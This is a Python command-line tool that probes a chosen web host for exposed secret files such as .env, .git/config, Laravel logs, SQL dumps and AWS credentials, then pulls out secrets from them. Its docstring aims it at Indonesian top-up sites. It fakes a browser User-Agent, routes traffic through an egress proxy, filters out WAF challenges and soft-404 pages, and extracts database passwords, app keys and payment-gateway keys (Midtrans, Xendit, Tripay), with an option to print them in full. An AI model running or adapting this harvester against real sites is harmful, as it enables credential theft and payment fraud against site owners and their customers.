#!/usr/bin/env python3
"""Direct-fetch exposed config and secret files.

Not an LFI. No inclusion parameter, no traversal — this asks the web server for
a path it should never have routed, and reads whatever comes back. Indonesian
top-up stacks are overwhelmingly Laravel on shared cPanel hosting, where the
document root is the public dir but the deploy has been done wrong often enough
that `.env`, `storage/logs/laravel.log` and `.git/config` are reachable at the
root.

The hard part is not the path list. It is telling a real hit from the three
things that fake one:
  * SPA fallback      — every path returns index.html with 200
  * soft-404          — the error page also returns 200
  * WAF challenge     — 200 with a "Just a moment" body
All three are killed by one measurement: fetch a random path first, hash the
body, and treat any candidate whose normalized body hash matches as absent.

Exit: 0 found something, 3 nothing found, 4 everything blocked, 5 usage/error.
"""
from __future__ import annotations

import argparse
import hashlib
import json
import os
import re
import secrets
import sys
import urllib.error
import urllib.request

MAX_BODY = 256 * 1024  # a 40 MB laravel.log is not more proof than its first page

# Ordered cheapest-signal-first. Each entry is one request; the list stays short
# on purpose — a 200-path brute force gets the egress banned before it finds
# anything, and these are the paths that actually leak on this stack.
PATHS = [
    "/.env",
    "/.env.local",
    "/.env.production",
    "/.env.backup",
    "/.env.bak",
    "/.env.old",
    "/.env.save",
    "/.env.example",
    "/.git/config",
    "/.git/HEAD",
    "/.gitignore",
    "/storage/logs/laravel.log",
    "/logs/laravel.log",
    "/.aws/credentials",
    "/config.php",
    "/wp-config.php",
    "/phpinfo.php",
    "/info.php",
    "/server-status",
    "/_ignition/health-check",
    "/telescope/requests",
    "/horizon/api/stats",
    "/actuator/env",
    "/actuator/heapdump",
    "/composer.json",
    "/composer.lock",
    "/.vscode/settings.json",
    "/.idea/workspace.xml",
    "/docker-compose.yml",
    "/Dockerfile",
    "/.htpasswd",
    "/backup.sql",
    "/dump.sql",
]

CHALLENGE_MARKERS = [
    "just a moment",
    "checking your browser",
    "verifying you are human",
    "enable javascript and cookies",
    "attention required",
    "cf-mitigated",
]

# Dotenv-shaped line. Anchored per line so an HTML page cannot satisfy it.
DOTENV_RE = re.compile(r"^\s*([A-Z][A-Z0-9_]{1,63})\s*=\s*(.{1,300})$", re.M)

# Keys worth printing. Substring match, upper-case.
INTERESTING = (
    "APP_KEY", "SECRET", "TOKEN", "PASSWORD", "PASSWD", "PASS",
    "PRIVATE", "DSN", "DATABASE", "DB_", "REDIS", "MAIL_",
    "MIDTRANS", "XENDIT", "TRIPAY", "DOKU", "NICEBILL", "DUITKU", "IPAYMU",
    "TELEGRAM", "WHATSAPP", "WA_", "FONNTE", "SMTP", "AWS_",
    "QRIS", "SANDBOX", "PRODUCTION",
)

# Non-dotenv shapes: config.php arrays, phpinfo output, git config, laravel log.
SIGNATURE_RES = [
    ("git_repo", re.compile(r"^\s*\[core\]", re.M)),
    ("git_ref", re.compile(r"^ref:\s+refs/heads/\S+", re.M)),
    ("php_config", re.compile(r"(DB_PASSWORD|DB_DATABASE|APP_KEY)\s*['\"]?\s*=>", re.M)),
    ("phpinfo", re.compile(r"<title>phpinfo\(\)</title>", re.I)),
    ("laravel_log", re.compile(r"^\[\d{4}-\d{2}-\d{2}[ T]\d{2}:\d{2}:\d{2}", re.M)),
    ("ignition", re.compile(r'"message"\s*:\s*"', re.M)),
    ("spring_env", re.compile(r'"propertySources"\s*:', re.M)),
    ("composer_json", re.compile(r'"require"\s*:\s*\{', re.M)),
    ("private_key", re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----", re.M)),
    ("aws_key", re.compile(r"\b(AKIA|ASIA)[0-9A-Z]{16}\b")),
    ("midtrans_key", re.compile(r"\b(Mid|SB-Mid)-(server|client)-[A-Za-z0-9_-]{10,}")),
    ("telegram_token", re.compile(r"\b\d{8,10}:[A-Za-z0-9_-]{35}\b")),
]

REDACT_SHOW = 6


def norm_hash(body: bytes) -> str:
    """Hash a body with volatile bits removed, so a per-request nonce in the
    fallback page does not defeat the comparison."""
    text = body.decode("utf-8", "replace")
    text = re.sub(r"\b[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}\b", "", text, flags=re.I)
    text = re.sub(r"\b\d{9,}\b", "", text)
    text = re.sub(r"\s+", " ", text)
    return hashlib.sha256(text.strip().encode()).hexdigest()


def fetch(url: str, timeout: float, proxy: str = "") -> tuple[int, dict, bytes, str]:
    """One bounded GET. Returns (status, headers, body, error)."""
    req = urllib.request.Request(url, headers={
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Accept": "*/*",
        "Accept-Encoding": "identity",
    })
    handlers = []
    if proxy:
        handlers.append(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
    opener = urllib.request.build_opener(*handlers)
    try:
        with opener.open(req, timeout=timeout) as r:
            return r.status, dict(r.headers), r.read(MAX_BODY), ""
    except urllib.error.HTTPError as e:
        try:
            body = e.read(MAX_BODY)
        except Exception:
            body = b""
        return e.code, dict(e.headers or {}), body, ""
    except Exception as e:  # noqa: BLE001 - one dead path must not kill the sweep
        return 0, {}, b"", f"{type(e).__name__}: {e}"


def classify(status: int, body: bytes, baseline_hash: str) -> str:
    """found | protected | fallback | blocked | absent."""
    text = body.decode("utf-8", "replace").lower()
    if any(m in text for m in CHALLENGE_MARKERS):
        return "blocked"
    if status in (401, 403):
        return "protected"
    if status in (404, 410):
        return "absent"
    if not body.strip():
        return "absent"
    if status == 200 and norm_hash(body) == baseline_hash:
        return "fallback"  # SPA / soft-404: the body is the same page we get for garbage
    if status == 200:
        return "found"
    return "absent"


def redact(value: str, show: bool) -> str:
    value = value.strip().strip('"').strip("'")
    if show or len(value) <= REDACT_SHOW:
        return value
    return f"{value[:REDACT_SHOW]}…({len(value)} chars)"


def extract(body: bytes, show: bool) -> list[dict]:
    """Pull the secrets out of a body that already classified as `found`."""
    text = body.decode("utf-8", "replace")
    out: list[dict] = []

    for m in DOTENV_RE.finditer(text):
        key, val = m.group(1), m.group(2).strip()
        if not val or val.startswith("#"):
            continue
        if not any(k in key for k in INTERESTING):
            continue
        out.append({"kind": "dotenv", "key": key, "value": redact(val, show)})

    for name, rx in SIGNATURE_RES:
        hit = rx.search(text)
        if hit:
            sample = hit.group(0)[:120]
            out.append({"kind": name, "key": name, "value": sample if show else redact(sample, show)})

    # Dedupe on (kind, key) keeping the first — a log repeats the same key per line.
    seen, uniq = set(), []
    for item in out:
        sig = (item["kind"], item["key"])
        if sig in seen:
            continue
        seen.add(sig)
        uniq.append(item)
    return uniq


def baseline(base: str, timeout: float, proxy: str) -> tuple[str, str]:
    """Fetch a path that cannot exist. Its body hash is the 'this is not a file'
    reference every later 200 is compared against."""
    probe = f"{base.rstrip('/')}/{secrets.token_hex(12)}"
    status, _h, body, err = fetch(probe, timeout, proxy)
    if err:
        return "", f"baseline unreachable: {err}"
    return norm_hash(body), f"baseline {status} {len(body)}B"


def cmd_sweep(a) -> int:
    bh, note = baseline(a.base, a.timeout, a.proxy)
    print(f"[baseline] {note}", file=sys.stderr)
    if not bh:
        return 5

    rows, found, blocked = [], 0, 0
    for path in PATHS:
        url = a.base.rstrip("/") + path
        status, headers, body, err = fetch(url, a.timeout, a.proxy)
        verdict = "error" if err else classify(status, body, bh)
        if verdict == "blocked":
            blocked += 1
        row = {"path": path, "status": status, "bytes": len(body), "verdict": verdict}
        if err:
            row["error"] = err
        if verdict == "found":
            found += 1
            row["secrets"] = extract(body, a.show)
            row["content_type"] = headers.get("Content-Type", headers.get("content-type", ""))
        rows.append(row)
        print(f"{verdict:9} {status:>3} {len(body):>7}B {path}", file=sys.stderr)

    print(json.dumps({"base": a.base, "found": found, "blocked": blocked, "results": rows}, indent=2))

    if found:
        return 0
    if blocked == len(PATHS):
        return 4
    return 3


def cmd_check(a) -> int:
    """One path, fully extracted. Use when you already know the path."""
    bh, _note = baseline(a.base, a.timeout, a.proxy)
    url = a.base.rstrip("/") + a.path
    status, headers, body, err = fetch(url, a.timeout, a.proxy)
    if err:
        print(json.dumps({"path": a.path, "error": err}), file=sys.stderr)
        return 5
    verdict = classify(status, body, bh)
    print(json.dumps({
        "path": a.path,
        "status": status,
        "bytes": len(body),
        "verdict": verdict,
        "content_type": headers.get("Content-Type", ""),
        "secrets": extract(body, a.show) if verdict == "found" else [],
        "head": body[:600].decode("utf-8", "replace") if verdict == "found" else "",
    }, indent=2))
    return 0 if verdict == "found" else (4 if verdict == "blocked" else 3)


def selfcheck() -> int:
    # 1. an identical body is fallback, never a hit — the SPA-fallback killer
    h = norm_hash(b"<html>index</html>")
    assert classify(200, b"<html>index</html>", h) == "fallback"
    # 2. volatile nonce does not defeat it
    assert norm_hash(b'<html>req 550e8400-e29b-41d4-a716-446655440000</html>') == norm_hash(b"<html>req </html>")
    # 3. a different body at 200 is a hit
    assert classify(200, b"APP_KEY=base64:abc", h) == "found"
    # 4. challenge page at 200 is blocked, not found
    assert classify(200, b"<html>Just a moment...</html>", h) == "blocked"
    # 5. empty 200 is absent
    assert classify(200, b"   ", h) == "absent"
    # 6. 403 is protected — the path exists
    assert classify(403, b"", h) == "protected"
    # 7. dotenv extraction, and the value is redacted by default
    got = extract(b"APP_KEY=base64:SUPERSECRETVALUE\nDEBUG=false\nMIDTRANS_SERVER_KEY=SB-Mid-server-abc123", False)
    keys = {g["key"] for g in got}
    assert "APP_KEY" in keys and "MIDTRANS_SERVER_KEY" in keys
    assert "DEBUG" not in keys  # not interesting
    app = next(g for g in got if g["key"] == "APP_KEY")
    assert "SUPERSECRETVALUE" not in app["value"]
    assert app["value"].startswith("base64")
    # 8. --show prints the value
    got2 = extract(b"APP_KEY=base64:SUPERSECRETVALUE", True)
    assert got2[0]["value"] == "base64:SUPERSECRETVALUE"
    # 9. git config recognised
    got3 = extract(b"[core]\n\trepositoryformatversion = 0\n", False)
    assert any(g["kind"] == "git_repo" for g in got3)
    # 10. git HEAD recognised
    got4 = extract(b"ref: refs/heads/main\n", False)
    assert any(g["kind"] == "git_ref" for g in got4)
    # 11. laravel log recognised
    got5 = extract(b"[2026-12-12 10:00:00] production.ERROR: boom\n", False)
    assert any(g["kind"] == "laravel_log" for g in got5)
    # 12. a private key block is caught even without a dotenv key
    got6 = extract(b"-----BEGIN RSA PRIVATE KEY-----\nMIIE...", False)
    assert any(g["kind"] == "private_key" for g in got6)
    # 13. dedupe: one key repeated in a log is reported once
    got7 = extract(b"APP_KEY=a\nAPP_KEY=b\nAPP_KEY=c\n", True)
    assert sum(1 for g in got7 if g["key"] == "APP_KEY") == 1
    print("selfcheck ok: 13 assertions")
    return 0


def main() -> int:
    p = argparse.ArgumentParser(description="direct-fetch exposed config and secret files")
    sub = p.add_subparsers(dest="cmd", required=True)

    def common(sp):
        sp.add_argument("base", help="https://host")
        sp.add_argument("--timeout", type=float, default=10.0)
        sp.add_argument("--proxy", default=os.environ.get("ARTEX_EGRESS_PROXY", ""),
                        help="same egress as the rest of the run (default $ARTEX_EGRESS_PROXY)")
        sp.add_argument("--show", action="store_true", help="print full secret values, not redacted")

    common(sub.add_parser("sweep", help="baseline, then the whole path list"))
    pc = sub.add_parser("check", help="one path, fully extracted")
    common(pc)
    pc.add_argument("path", help="/.env")
    sub.add_parser("selfcheck", help="offline assertions")

    a = p.parse_args()
    if a.cmd == "sweep":
        return cmd_sweep(a)
    if a.cmd == "check":
        return cmd_check(a)
    return selfcheck()


if __name__ == "__main__":
    sys.exit(main())
